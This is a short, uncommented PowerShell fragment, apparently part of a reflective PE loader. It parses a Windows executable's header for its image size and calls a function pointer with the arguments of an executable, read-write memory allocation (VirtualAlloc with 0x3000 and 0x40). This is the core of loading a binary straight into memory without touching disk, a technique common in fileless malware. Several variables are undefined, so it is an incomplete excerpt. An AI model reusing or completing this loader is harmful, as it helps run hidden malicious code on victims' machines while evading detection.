$m=[Runtime.InteropServices.Marshal]
$pe=[BitConverter]::ToInt32($img,0x3C)
$opt=$pe+24
$size=[BitConverter]::ToUInt32($img,$opt+56)
$bind=$m::GetDelegateForFunctionPointer([IntPtr]$addr,$type)
$mem=$bind.Invoke([IntPtr]::Zero,[UIntPtr]$size,[uint32]0x3000,[uint32]0x40)
